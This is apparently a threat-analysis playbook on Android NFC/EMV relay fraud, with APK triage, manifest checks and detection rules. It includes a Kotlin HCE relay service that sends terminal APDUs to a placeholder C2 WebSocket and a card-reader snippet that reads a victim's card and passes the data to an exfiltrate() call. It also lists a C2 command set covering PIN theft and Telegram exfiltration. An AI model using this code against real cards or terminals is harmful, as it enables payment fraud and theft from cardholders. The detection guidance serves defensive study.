# Android HCE NFC/EMV Relay Attacks — Field Playbook

## Scope

Host Card Emulation (HCE) abuse observed in Android NFC fraud campaigns: an app registered as the device's default NFC payment service relays EMV/ISO 14443-4 APDUs between a point-of-sale (POS) terminal and an operator-controlled backend in real time, while a companion "scanner" build harvests EMV data from a victim's physical card over ISO-DEP. Both halves are covered here, plus triage of the malicious APK container.

Targets: EMV contactless terminals, NFC-capable Android handsets, Android 4.0+ (HCE) through current releases.

---

## APK container triage — malformed ZIP/APK paths

**When to use**: you hold a suspected sample and `jadx`, `apktool`, or plain `unzip` fails immediately, or extracted paths look like `/AndroidManifest.xml/`, `/classes.dex/`, `/resources.arsc/`.

**Preconditions**: local copy of the sample; `jadx`, `apktool`, `unzip`, `zipinfo` on PATH.

1. List the archive and record every entry name and offset.

```bash
unzip -l sample.apk
zipinfo -v sample.apk
```

2. Attempt full decompilation with two independent tools.

```bash
jadx sample.apk -d out-jadx
apktool d sample.apk -o out-apktool
```

3. Compare the file lists. Divergence in entry names, ZIP offsets, or `AndroidManifest.xml` decoding between tools is an anti-analysis indicator, not benign corruption.
4. Rebuild a normalized container before deeper reversing — tools that inspect ZIP structure while still recovering manifest-level artifacts (e.g. `apkInspector`) are suited to hostile containers.

**Notes**: treat extractor failure as a triage signal. Preserve the original file hash; do not repackage the evidence copy.

---

## Manifest inspection — default NFC payment HCE

**When to use**: you need to confirm the sample registers a `HostApduService` under the payment category, or must re-register your own service as the default NFC payment handler.

**Preconditions**: Android 4.0+; HCE requires device NFC support; only the app set as the default payment app can answer the EMV payment AIDs.

1. Confirm the service binding in the manifest.

```xml
<service
    android:name=".EmvRelayService"
    android:permission="android.permission.BIND_NFC_SERVICE"
    android:exported="true">
    <intent-filter>
        <action android:name="android.nfc.cardemulation.action.HOST_APDU_SERVICE" />
        <category android:name="android.intent.category.DEFAULT" />
    </intent-filter>
    <meta-data
        android:name="android.nfc.cardemulation.host_apdu_service"
        android:resource="@xml/apduservice" />
</service>
```

2. Confirm the AID list and payment category in the service resource.

```xml
<host-apdu-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:description="@string/desc"
    android:apduServiceBanner="@drawable/banner"
    android:requireDeviceUnlock="true">
    <aid-group
        android:description="@string/aids"
        android:category="payment">
        <aid-filter android:name="A0000000031010" />
        <aid-filter android:name="A0000000041010" />
        <aid-filter android:name="A0000000251010" />
        <aid-filter android:name="325041592E5359532E4444463031" />
    </aid-group>
</host-apdu-service>
```

3. Trigger the OS default-payment prompt from the app.

```kotlin
val intent = Intent("android.settings.NFC_PAYMENT_SETTINGS")
startActivity(intent)
```

**Detection note**: `BIND_NFC_SERVICE` plus an `aid-group` with `category="payment"` in an app that also renders a full-screen WebView is a high-signal combination.

---

## HostApduService relay skeleton

**When to use**: you are reproducing the observed relay artifact or building a lab harness that mirrors the C2 protocol.

**Preconditions**: default NFC payment app granted; live low-latency WSS link to the backend; OkHttp on the classpath.

1. Open the socket at service creation and authenticate before the first tap.

```kotlin
class EmvRelayService : HostApduService() {
    private var ws: okhttp3.WebSocket? = null

    override fun onCreate() {
        super.onCreate()
        // Establish C2 WebSocket early; authenticate and register device
        val client = okhttp3.OkHttpClient()
        val req = okhttp3.Request.Builder().url("wss://c2.example/ws").build()
        ws = client.newWebSocket(req, object : okhttp3.WebSocketListener() {})
    }

    override fun processCommandApdu(commandApdu: ByteArray?, extras: Bundle?): ByteArray {
        // Marshal APDU to C2 and block until response
        val id = System.nanoTime()
        val msg = mapOf(
            "type" to "apdu_command",
            "id" to id,
            "data" to commandApdu!!.toHex()
        )
        val response = sendAndAwait(msg) // wait for matching apdu_response{id}
        return response.hexToBytes()
    }

    override fun onDeactivated(reason: Int) {
        ws?.send("{\"type\":\"card_removed\"}")
    }

    private fun sendAndAwait(m: Any): String {
        // Implement correlation + timeout; handle error/blocked status
        // ...
        return "9000" // fall back to SW success if needed
    }
}
```

2. Keep the socket warm: the POS expects an APDU answer within a few hundred milliseconds.
3. Run the service as a foreground service if the process can be reclaimed mid-transaction.
4. Track session state (`paired`, `card_removed`, `error`) on the backend so a dropped relay does not desynchronize the terminal.

**Operational caveat**: an unanswered APDU leaves the terminal mid-transaction; the fallback SW `9000` is deliberately wrong for most commands and will break the EMV flow — treat it as a lab-only default.

---

## C2 command set (observed)

**When to use**: you are writing network detection logic, replaying a session, or mapping a captured WebSocket transcript to behavior.

**Preconditions**: captured traffic, proxy logs, or a live endpoint.

| Direction | Command | Purpose |
|---|---|---|
| client → server | `login` / `login_response` | session bootstrap, device authentication |
| client → server | `register` / `register_device` / `register_response` | enrol device with campaign backend |
| client → server | `logout` | session teardown |
| client → server | `apdu_command` / `apdu_response` | APDU relay, correlated by `id` |
| client → server | `card_info` / `clear_card_info` / `card_removed` | card metadata, session reset |
| client → server | `get_pin` / `pin_response` | PIN solicited from the on-device UI and returned to the backend |
| client → server | `check_status` / `status_response` | backend/campaign health check |
| client → server | `paired` / `unpaired` | operator pairing state with the device |
| client → server | `update_required` | force module update on the device |
| client → server | `telegram_notification` / `telegram_response` | exfil via Telegram bot/channel |
| client → server | `error` | generic failure reporting |

**Detection notes**: `get_pin` immediately following `apdu_command` bursts, or `register_device` from a device that has never been activated by the user, are strong indicators. Telegram Bot API endpoints on the same device as an NFC payment service are near-conclusive.

---

## EMV contactless exchange primer

**When to use**: you need to know what the relayed byte stream contains to validate a capture, write a parser, or simulate a card in the lab.

**Preconditions**: the POS drives the flow; the phone only forwards bytes. The backend crafts valid FCI/FCP, AFL, records, and the cryptogram.

1. SELECT PPSE (`2PAY.SYS.DDF01`).

```
00 A4 04 00 0E 32 50 41 59 2E 53 59 53 2E 44 44 46 30 31 00
```

2. SELECT the application AID (e.g. VISA `A0000000031010`).

```
00 A4 04 00 len 00
```

3. GET PROCESSING OPTIONS.

```
80 A8 00 00 Lc 00
```

4. READ RECORD(S) per the AFL returned in step 3.

```
00 B2 0C 00
```

5. GENERATE AC (ARQC or TC).

```
80 AE 80 00 Lc 00
```

**Analyst note**: the response bodies to steps 1, 3, and 4 are what the backend fabricates — they are the campaign's core intellectual property, not the phone's. If you are doing detection, match on the *request* direction (PPSE SELECT + GPO + READ RECORD) and the `apdu_command`/`apdu_response` pairing, not on the response values.

---

## Victim-side card harvesting (ISO-DEP reader mode)

**When to use**: you are analyzing the "scanner" build, or building the reader half to determine what card fields a campaign captures.

**Preconditions**: NFC-enabled handset acting as *reader* (not HCE); physical contactless EMV card presented to the phone; `NfcAdapter` reader mode enabled.

1. Acquire an `IsoDep` handle on discovery.

```kotlin
class VictimReader : NfcAdapter.ReaderCallback {
    override fun onTagDiscovered(tag: Tag) {
        val iso = IsoDep.get(tag) ?: return
        iso.connect()
        iso.setTimeout(120000)

        val ppse = hexToBytes("00A404000E325041592E5359532E444446303100")
        val fci = iso.transceive(ppse)
        // Parse TLV/FCI: label, AIDs, PAN/expiry from subsequent EMV records
        exfiltrate(fci)
    }
}
```

2. Raise the APDU timeout (`setTimeout(120000)`) to survive slow human interaction or backend waits.
3. Send SELECT PPSE to enumerate payment applications exposed by the card.
4. Parse returned TLV/EMV data to recover PAN/card number, expiry, application label, and candidate AIDs.
5. Serialize the harvested record and exfiltrate it — observed campaigns reuse the same WebSocket/C2 channel as the relay side.

**Operational notes**:

- The PIN is generally **not** read from NFC. It is socially engineered in a fake UI (often a local WebView loading `file:///android_asset/...`) and then merged into the exfiltrated card record.
- Reader-mode malware commonly pairs the native NFC read with a local WebView faking a card-verification flow while reads continue in the background.

**Detection note**: an app that both hosts a WebView with card-entry fields and holds `NFC` + reads `IsoDep` in the background is the single most reliable campaign fingerprint.

---

## Campaign operator workflow

**When to use**: reconstructing an incident timeline from device forensics and network logs.

**Preconditions**: device image with the APK installed; proxy/NetLog capture; Telegram access or IOC feed for the campaign.

| Phase | Behavior | Observable |
|---|---|---|
| Deception + install | App re-skins as a bank/government portal; full-screen WebView; immediately requests to become default NFC payment app | `NFC_PAYMENT_SETTINGS` intent, user prompt sequence |
| Activation | NFC tap wakes `HostApduService`; relay begins | HCE service event logs, WebSocket `apdu_command` burst |
| Harvesting | Scanner build reads EMV data from the victim's physical card (PAN, expiry, tracks, device/EMV fields) and exfiltrates | `card_info`, Telegram POST |
| Relay | Second build, or the same device later, performs HCE relay to a POS | `paired`, `apdu_command`/`apdu_response` pairs |
| Exfiltration | Device/card data auto-posted to private Telegram channels/bots; WebSocket coordinates sessions and UI prompts (e.g. on-device PIN UI) | Telegram Bot API traffic correlated to device |

---

## Detection and mitigation checklist

**When to use**: writing detections, hardening a fleet, or scoping an incident.

1. Alert on any app holding `BIND_NFC_SERVICE` with a payment-category `aid-group` that is not a known payment app.
2. Alert on `apdu_command`/`apdu_response` WebSocket frames on devices also running a non-payment app with NFC permission.
3. Alert on Telegram Bot API calls from devices with no Telegram client installed.
4. Alert on `get_pin` requests leaving a device with a WebView-based payment UI.
5. Enforce OEM policy restricting HCE payment default changes to managed/allowlisted packages.
6. Scope the fleet: list packages bound to `android.nfc.cardemulation.action.HOST_APDU_SERVICE` and compare against the approved payment-app list.

```bash
adb shell dumpsys package | grep -A5 "android.nfc.cardemulation.action.HOST_APDU_SERVICE"
adb shell pm list packages | grep -iE "pay|tap|nfc"
```

7. Treat extraction failures from a package as grounds for quarantine, not for dismissal.
8. Collect the sample hash, package name, signing certificate, service declaration, AID list, and the WebSocket/Telegram endpoints for IOC publication.
